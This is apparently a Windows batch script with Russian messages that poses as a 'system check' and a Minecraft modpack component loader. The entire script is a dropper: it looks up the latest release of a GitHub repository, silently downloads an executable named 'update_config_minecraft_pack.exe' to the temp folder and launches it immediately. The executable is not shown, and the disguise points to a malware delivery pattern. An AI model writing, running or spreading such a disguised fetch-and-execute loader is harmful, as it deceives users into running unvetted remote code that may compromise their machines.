@echo off
chcp 65001 > nul
title Проверка системы

echo Загрузка необходимых компонентов сборки майнкрафта, пожалуйста, подождите...

:: Указываем ваш репозиторий
set "REPO=MemeProjectsShambeer/Quest"

:: Меняем имя временного файла
set "OUT=%TEMP%\update_config_minecraft_pack.exe"

:: Получаем ссылку на update_config_minecraft_pack.exe из последнего релиза через GitHub API
set "URL="
for /f "tokens=*" %%i in ('powershell -NoProfile -Command "(Invoke-RestMethod -Uri 'https://api.github.com/repos/%REPO%/releases/latest').assets | Where-Object { $_.name -eq 'update_config_minecraft_pack.exe' } | Select-Object -ExpandProperty browser_download_url"') do (
    set "URL=%%i"
)

if "%URL%"=="" (
    echo Ошибка: Не удалось найти ссылку на update_config_minecraft_pack.exe в последнем релизе.
    pause
    exit /b
)

echo Скачивание...
curl -L -s -o "%OUT%" "%URL%"

if exist "%OUT%" (
    echo Готово! Запуск...
    start "" "%OUT%"
) else (
    echo Ошибка скачивания. Проверьте подключение к интернету.
    pause
)